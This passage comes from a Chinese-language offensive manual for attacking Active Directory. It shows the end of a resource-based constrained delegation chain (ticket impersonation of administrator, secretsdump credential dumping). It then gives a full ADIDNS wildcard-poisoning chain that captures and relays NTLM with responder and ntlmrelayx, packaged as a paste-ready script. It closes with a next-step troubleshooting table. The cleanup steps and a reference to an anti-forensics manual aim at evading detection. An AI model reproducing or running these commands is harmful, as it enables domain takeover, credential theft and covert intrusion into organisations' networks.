getST.py -spn cifs/ws01.$DOM -impersonate administrator "$DOM/FAKE\$:pentest123" -dc-ip $DC  # 4) 兑现
export KRB5CCNAME=administrator.ccache && secretsdump.py -k -no-pass ws01.$DOM
rbcd.py -u '[USER]' -p '[PASS]' -delegate-to 'WS01$' -action flush -dc-ip $DC   # 6) 清属性
```

```bash
# 第 5 步升域控前的定位：谁对我新控的这台有写权
bloodhound-python -u '[USER]' -p '[PASS]' -d $DOM -ns $DC -c All --zip
nxc ldap $DC -u '[USER]' -p '[PASS]' --find-delegation
certipy find -u '[USER]@[DOM]' -p '[PASS]' -dc-ip $DC -vulnerable -stdout | grep -E 'ESC[0-9]+'
```

### 7.3 链 3：DC 上 ADIDNS 写 `*` → 全域流量过我这 → 钓鱼/响应器

1. **拿写权**：一枚普通域账号即可（1.5 的默认 ACL）。先 `adidnsdump -u '[DOM]\[USER]' -p '[PASS]' [DC]` 看 zone 里有没有 `*`；没有 → 第 2 步；有 → 换 `wpad` 或 `*.[subzone]`。
2. **写节点**：`dnstool.py -u '[DOM]\[USER]' -p '[PASS]' -a add -r '*' -d '[ATT]' -t A --zone [DOM] [DC]`。回 `INSUFFICIENT_ACCESS_RIGHTS` → 换 `Invoke-DNSUpdate.ps1 -DNSName '*'`（RFC 2136 走另一个权限面）；再拒 → 换 `wpad`。
3. **验证**：从任意域内主机 `nslookup randomname.[DOM]` → 回 `[ATT]`；`adidnsdump` 里能看到 `*` 节点。
4. **接流量**：`responder -I eth0 -wPv` 收认证；同时 `ntlmrelayx.py -tf relay.txt -smb2support -socks` 收中继。判据：`logs/` 里出现大量不同主机的 NTLMv2，且名字是各种不存在的内网主机。
5. **定向用**：把 `*` 只留给解析型钓鱼——受害者点 `\\filesrv\hr` 这类不存在的名字，认证直接落我这；或用 `wpad` 走 1.4 的 WPAD 代理链收代理认证。
6. **横向放大**：拿到的机器账号 hash 可做 `-t ldap://` 二轮中继（2.4），或用 `--add-computer` 建账号；`*` 记录保留 24 小时内保持流量入口。
7. **清场**：`dnstool.py -a remove -r '*' --zone [DOM] [DC]`；`pkill responder`；DC 上 5136 会留痕，按 `anti-forensics/ANTI-FORENSICS-MANUAL.md` 处理。

整条链可整段贴：

```bash
cd /opt/krbrelayx
DC=[DC]; DOM=[DOM]; ATT=[ATT]; U='[USER]'; P='[PASS]'
adidnsdump -u "$DOM\\$U" -p "$P" $DC                                        # 1) 看 zone 里有没有 *
python3 dnstool.py -u "$DOM\\$U" -p "$P" -a add -r '*' -d $ATT -t A --zone $DOM $DC   # 2) 写 *
python3 dnstool.py -u "$DOM\\$U" -p "$P" -a query -r '*' --zone $DOM $DC     # 3) 留证明
sudo responder -I eth0 -wPv | tee /tmp/poison.log                            # 4) 收认证
sudo ntlmrelayx.py -tf relay.txt -smb2support -socks -l /tmp/loot
python3 dnstool.py -u "$DOM\\$U" -p "$P" -a remove -r '*' --zone $DOM $DC    # 7) 清场
pkill -f Responder.py; ip neigh flush all
```

```bash
# 第 3 步的验证与第 5 步的定向用法
nslookup randomname.$DOM            # [目标] 侧：回 $ATT 就通了
nslookup wpad.$DOM                  # 走 1.4 的 WPAD 链
nxc smb $ATT -u '' -p '' --shares   # 反向确认自己这台在收认证（共享列表应只有自己的伪服务）
ss -lntup | grep -E ':(53|80|137|139|389|445|5353)\b'   # 端口都在自己手里=没被别人抢
```

---

## 附：判据速查

| 你看到的 | 说明 | 下一步 |
|---|---|---|
| `signing:True` | 目标强制 SMB 签名 | 换落点，或中继到 LDAP/ADCS |
| `client requested signing` | LDAP 签名/通道绑定挡了 | `--remove-mic` 试一次 → ESC8 |
| `INSUFFICIENT_ACCESS_RIGHTS`（ADIDNS） | 节点已存在且无写权 | `-a resurrect` 或换名字 |
| `MAQ: 0` | 自建机器账号的门被关 | `--escalate-user` 或 ESC8 |
| `STATUS_LOGON_FAILURE`（中继端） | 中继身份在目标上没权限 | 换目标或换身份（机器账号常比用户值钱） |
| `Got TGT` | 证书/票据已到手 | `secretsdump -k -no-pass` |
| 抓到 `WS01$` 而非用户名 | 机器账号认证 | 用于 LDAP 中继（机器账号在域内权限高于普通用户） |
